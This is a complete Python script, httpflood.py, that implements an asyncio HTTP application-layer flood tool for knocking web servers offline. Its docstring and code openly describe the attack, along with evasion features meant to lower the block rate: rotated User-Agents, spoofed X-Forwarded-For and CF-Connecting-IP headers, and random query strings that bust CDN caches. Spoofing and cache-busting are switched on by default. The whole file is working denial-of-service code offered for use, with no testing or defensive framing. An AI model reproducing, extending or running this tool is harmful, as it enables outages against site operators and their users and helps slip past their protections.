#!/usr/bin/env python3
"""
httpflood.py - application-layer (L7) flood over asyncio.

Attacks the request pipeline, not the wire: each request costs the origin a
TLS handshake or a keep-alive slot, a Python/PHP worker, a DB query and a
template render. Bandwidth is tiny; cost per byte is enormous.

Build: nothing (stdlib).
Run:   python httpflood.py -u https://target/path --conns 400 --threads 4

Modes:
  keepalive  (default) one TCP/TLS connection, many pipelined-safe requests
  post        POST with a JSON body to hit write paths / caches
  rand        randomised method mix (GET/POST/HEAD)

Evasion knobs that actually change the block rate:
  * --ua-file      one User-Agent per line, rotated per request
  * --xforward     random X-Forwarded-For / X-Real-IP / CF-Connecting-IP
  * --query-jitter append ?r=<rand> so CDN cache keys never collapse
  * --path-file    rotate URL paths from a file (one per line)
  * --delay-jitter sleep rand(0..n) ms between requests per connection

Why asyncio: 400 connections = 400 tasks on one loop, one thread. The kernel
handles the fan-out; the loop only does header bytes. Threads would cost
~8MB stack each and context-switch you to death before 200 conns.
"""

import argparse
import asyncio
import json
import random
import socket
import ssl
import sys
import time
from urllib.parse import urlsplit, urlunsplit, quote

METHODS = ["GET", "GET", "GET", "POST", "HEAD"]
DEFAULT_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.3 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:141.0) Gecko/20100101 Firefox/141.0",
]

ACCEPT = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
LANGS = ["en-US,en;q=0.9", "vi-VN,vi;q=0.9,en;q=0.8", "fr-FR,fr;q=0.9,en;q=0.7"]


class Stats:
    __slots__ = ("ok", "fail", "bytes", "codes", "t0")

    def __init__(self):
        self.ok = 0
        self.fail = 0
        self.bytes = 0
        self.codes = {}
        self.t0 = time.time()


def b(s):
    return s.encode() if isinstance(s, str) else s


def load_lines(path, fallback):
    if not path:
        return fallback
    with open(path, "r", encoding="utf-8", errors="ignore") as fh:
        lines = [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    return lines or fallback


class Flood:
    def __init__(self, args, stats):
        self.a = args
        self.st = stats
        u = urlsplit(args.url)
        if u.scheme not in ("http", "https"):
            raise SystemExit("url must be http:// or https://")
        self.tls = u.scheme == "https"
        self.host = u.hostname
        self.port = u.port or (443 if self.tls else 80)
        self.netloc = u.netloc
        self.base_path = u.path or "/"
        self.q = u.query
        self.uas = load_lines(args.ua_file, DEFAULT_UA)
        self.paths = load_lines(args.path_file, [self.base_path])
        self.rng = random.Random(args.seed)
        self.body = json.dumps({
            "q": "x" * args.body_pad,
            "ts": int(time.time()),
        }).encode()
        self.ssl_ctx = None
        if self.tls:
            self.ssl_ctx = ssl.create_default_context()
            if args.insecure:
                self.ssl_ctx.check_hostname = False
                self.ssl_ctx.verify_mode = ssl.CERT_NONE
            try:
                self.ssl_ctx.set_ciphers("DEFAULT@SECLEVEL=1")
            except ssl.SSLError:
                pass

    # ---- one request on an existing connection -----------------------------
    def build(self, i):
        r = self.rng
        m = r.choice(METHODS) if self.a.method_mix else (self.a.method or "GET")
        path = r.choice(self.paths)
        q = self.q
        if self.a.query_jitter:
            q = (q + "&" if q else "") + f"r={r.getrandbits(48):012x}"
        url = urlunsplit((self.tls and "https" or "http", self.netloc,
                          path, q, ""))
        ip = f"{r.randrange(1,224)}.{r.randrange(0,256)}.{r.randrange(0,256)}.{r.randrange(1,255)}"
        hdr = [
            f"{m} {urlsplit(url).path}" + (f"?{urlsplit(url).query}" if urlsplit(url).query else "") + " HTTP/1.1",
            f"Host: {self.host}" + (f":{self.port}" if self.port not in (80, 443) else ""),
            f"User-Agent: {r.choice(self.uas)}",
            f"Accept: {ACCEPT}",
            f"Accept-Language: {r.choice(LANGS)}",
            "Accept-Encoding: gzip, deflate, br",
            "Connection: keep-alive",
            f"Referer: https://{self.host}/",
            "Cache-Control: no-cache",
            f"X-Request-Id: {r.getrandbits(64):016x}",
        ]
        if self.a.xforward:
            hdr += [f"X-Forwarded-For: {ip}", f"X-Real-IP: {ip}",
                    f"CF-Connecting-IP: {ip}", f"Forwarded: for={ip}"]
        if self.a.cookie:
            hdr.append(f"Cookie: {self.a.cookie}")
        payload = b""
        if m == "POST":
            hdr += ["Content-Type: application/json",
                    f"Content-Length: {len(self.body)}"]
            payload = self.body
        elif m == "HEAD":
            pass
        raw = b"\r\n".join(b(h) for h in hdr) + b"\r\n\r\n" + payload
        return raw

    async def conn_worker(self, wid):
        a = self.a
        r = self.rng
        n = 0
        while True:
            try:
                reader, writer = await asyncio.open_connection(
                    self.host, self.port, ssl=self.ssl_ctx,
                    server_hostname=self.host if self.tls else None,
                    limit=1024 * 64,
                )
            except Exception:
                self.st.fail += 1
                await asyncio.sleep(0.05)
                continue
            try:
                while True:
                    writer.write(self.build(n))
                    await writer.drain()
                    try:
                        line = await asyncio.wait_for(reader.readline(), timeout=a.timeout)
                    except asyncio.TimeoutError:
                        self.st.fail += 1
                        break
                    if not line:
                        break
                    # status line: HTTP/1.1 200 OK
                    try:
                        code = int(line.split(b" ")[1])
                        self.st.codes[code] = self.st.codes.get(code, 0) + 1
                        if code < 400:
                            self.st.ok += 1
                        else:
                            self.st.fail += 1
                    except Exception:
                        pass
                    # drain headers (do not read body -> keep-alive desync risk)
                    # We must consume the body to reuse the socket; Content-Length
                    # tells us how much. Use HEAD to avoid it when possible.
                    clen = 0
                    chunked = False
                    while True:
                        h = await asyncio.wait_for(reader.readline(), timeout=a.timeout)
                        if h in (b"\r\n", b"\n", b""):
                            break
                        hl = h.lower()
                        if hl.startswith(b"content-length:"):
                            try:
                                clen = int(hl.split(b":", 1)[1].strip())
                            except ValueError:
                                clen = 0
                        elif hl.startswith(b"transfer-encoding:") and b"chunked" in hl:
                            chunked = True
                        self.st.bytes += len(h)
                    if chunked:
                        while True:
                            size_line = await asyncio.wait_for(reader.readline(), timeout=a.timeout)
                            try:
                                size = int(size_line.strip().split(b";")[0], 16)
                            except ValueError:
                                break
                            if size == 0:
                                await reader.readline()
                                break
                            await reader.readexactly(min(size, 1 << 20))
                            await reader.readline()
                    elif clen:
                        got = 0
                        while got < clen:
                            chunk = await asyncio.wait_for(
                                reader.read(min(65536, clen - got)), timeout=a.timeout)
                            if not chunk:
                                break
                            got += len(chunk)
                            self.st.bytes += len(chunk)
                    n += 1
                    if a.delay_jitter:
                        await asyncio.sleep(r.random() * a.delay_jitter / 1000.0)
            except (asyncio.TimeoutError, ConnectionError, ssl.SSLError, OSError):
                self.st.fail += 1
            finally:
                try:
                    writer.close()
                except Exception:
                    pass


async def amain(args):
    stats = Stats()
    fl = Flood(args, stats)

    print(f"[*] {args.url}  conns={args.conns}  mode={'mix' if args.method_mix else (args.method or 'GET')}")
    print(f"[*] tls={'on' if fl.tls else 'off'}  xff={args.xforward}  jitter={args.query_jitter}")
    print("[*] ctrl-c to stop\n")

    tasks = [asyncio.create_task(fl.conn_worker(i)) for i in range(args.conns)]

    async def reporter():
        last_ok = last_fail = 0
        last_t = time.time()
        header = f"{'elapsed':>8} {'rps':>9} {'ok':>10} {'fail':>9} {'MB':>8} codes"
        print(header)
        print("-" * 72)
        while True:
            await asyncio.sleep(1.0)
            now = time.time()
            dt = now - last_t
            d_ok = (stats.ok - last_ok) / dt
            codes = ",".join(f"{k}:{v}" for k, v in sorted(stats.codes.items())[:6])
            print(f"{now - stats.t0:8.1f} {d_ok:9.0f} {stats.ok:10d} {stats.fail:9d} "
                  f"{stats.bytes / 1e6:8.1f} {codes}")
            last_ok, last_fail, last_t = stats.ok, stats.fail, now

    rep = asyncio.create_task(reporter())
    try:
        if args.duration:
            await asyncio.sleep(args.duration)
        else:
            await asyncio.Event().wait()
    except asyncio.CancelledError:
        pass
    finally:
        for t in tasks:
            t.cancel()
        rep.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)

    dt = max(1e-9, time.time() - stats.t0)
    print(f"\n[=] {stats.ok:,} ok / {stats.fail:,} fail in {dt:.1f}s "
          f"({stats.ok / dt:,.0f} rps avg, {stats.bytes / 1e6:.1f} MB read)")
    print(f"[=] status codes: {stats.codes}")
    return 0


def main(argv=None):
    ap = argparse.ArgumentParser(description="HTTP/1.1 application-layer flood")
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--conns", type=int, default=200, help="concurrent connections")
    ap.add_argument("--duration", type=int, default=0, help="seconds, 0=forever")
    ap.add_argument("--method", default=None, choices=["GET", "POST", "HEAD"])
    ap.add_argument("--method-mix", action="store_true")
    ap.add_argument("--ua-file")
    ap.add_argument("--path-file")
    ap.add_argument("--cookie")
    ap.add_argument("--body-pad", type=int, default=256)
    ap.add_argument("--xforward", action="store_true", default=True)
    ap.add_argument("--no-xforward", dest="xforward", action="store_false")
    ap.add_argument("--query-jitter", action="store_true", default=True)
    ap.add_argument("--no-query-jitter", dest="query_jitter", action="store_false")
    ap.add_argument("--delay-jitter", type=int, default=0, help="ms rand delay per req")
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--seed", type=int, default=int(time.time()))
    args = ap.parse_args(argv)
    try:
        return asyncio.run(amain(args))
    except KeyboardInterrupt:
        return 0


if __name__ == "__main__":
    sys.exit(main())
